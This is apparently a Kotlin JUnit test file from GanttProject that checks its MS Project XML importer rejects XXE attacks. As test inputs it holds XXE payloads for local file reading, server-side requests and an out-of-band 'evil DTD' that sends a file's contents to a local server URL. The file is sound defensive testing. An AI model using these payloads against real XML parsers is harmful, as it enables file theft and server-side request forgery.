/*
 * Copyright 2026 BarD Software s.r.o., Dmitry Barashev.
 *
 * This file is part of GanttProject, an opensource project management tool.
 *
 * GanttProject is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 *  the Free Software Foundation, either version 3 of the License, or
 *  (at your option) any later version.
 *
 * GanttProject is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with GanttProject.  If not, see <http://www.gnu.org/licenses/>.
 */
package biz.ganttproject.impex.msproject2

import com.sun.net.httpserver.HttpServer
import net.sf.mpxj.MPXJException
import net.sourceforge.ganttproject.GanttProjectImpl
import net.sourceforge.ganttproject.importer.ImporterFromGanttFile
import org.junit.jupiter.api.AfterEach
import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertThrows
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.BeforeEach
import org.junit.jupiter.api.Test
import org.junit.jupiter.api.io.TempDir
import java.io.File
import java.net.InetAddress
import java.net.InetSocketAddress
import java.util.concurrent.CopyOnWriteArrayList

/**
 * Checks that MS Project XML files can't read local files or send HTTP requests using XML external entities (XXE).
 */
class ProjectFileImporterSecurityTest {
  @TempDir
  lateinit var tempDir: File

  private val project by lazy { GanttProjectImpl() }
  private val requests = CopyOnWriteArrayList<String>()
  private lateinit var server: HttpServer
  private lateinit var canary: File
  private val serverUrl get() = "http://127.0.0.1:${server.address.port}"

  @BeforeEach
  fun setUp() {
    initLocale()
    canary = File(tempDir, "canary.txt").also { it.writeText("CANARY") }
    server = HttpServer.create(InetSocketAddress(InetAddress.getByName("127.0.0.1"), 0), 0)
    server.createContext("/") { exchange ->
      requests.add(exchange.requestURI.toString())
      val response = if (exchange.requestURI.path == "/evil.dtd") evilDtd().toByteArray() else "SSRF".toByteArray()
      exchange.sendResponseHeaders(200, response.size.toLong())
      exchange.responseBody.use { it.write(response) }
    }
    server.start()
  }

  @AfterEach
  fun tearDown() {
    server.stop(0)
  }

  @Test
  fun `file without DOCTYPE is imported`() {
    import(doctype = "", taskName = "Task 1")
    assertEquals(listOf("Task 1"), taskNames())
  }

  @Test
  fun `external entity does not read a local file`() {
    assertRejected("""<!DOCTYPE Project [<!ENTITY xxe SYSTEM "${canary.toURI()}">]>""", "&xxe;")
  }

  @Test
  fun `external entity does not send HTTP requests`() {
    assertRejected("""<!DOCTYPE Project [<!ENTITY xxe SYSTEM "$serverUrl/ssrf">]>""", "&xxe;")
  }

  @Test
  fun `external DTD is not loaded and does not leak a local file`() {
    assertRejected("""<!DOCTYPE Project SYSTEM "$serverUrl/evil.dtd">""", "Task 1")
  }

  @Test
  fun `DOCTYPE without external references is rejected`() {
    assertRejected("""<!DOCTYPE Project [<!ENTITY a "internal">]>""", "&a;")
  }

  private fun assertRejected(doctype: String, taskName: String) {
    val error = assertThrows(MPXJException::class.java) { import(doctype, taskName) }
    assertEquals(emptyList<String>(), requests.toList())
    assertEquals(emptyList<String>(), taskNames())
    assertTrue(error.message!!.contains("DOCTYPE"), "The message should explain the failure: ${error.message}")
  }

  private fun import(doctype: String, taskName: String) {
    val file = File(tempDir, "project.xml")
    file.writeText("""
      $doctype
      <Project xmlns="http://schemas.microsoft.com/project"><Name>Test</Name><Tasks><Task>
        <UID>1</UID><ID>1</ID><Name>$taskName</Name>
        <Start>2026-01-01T08:00:00</Start><Finish>2026-01-02T17:00:00</Finish><Duration>PT8H0M0S</Duration>
      </Task></Tasks></Project>
      """.trimIndent())
    ProjectFileImporter(project, ImporterFromGanttFile.VisibleFieldsImpl(), file).run()
  }

  private fun taskNames() = project.taskManager.tasks.map { it.name }

  private fun evilDtd() = """
    <!ENTITY % file SYSTEM "${canary.toURI()}">
    <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM '$serverUrl/leak?x=%file;'>">
    %eval; %exfil;
    """.trimIndent()
}
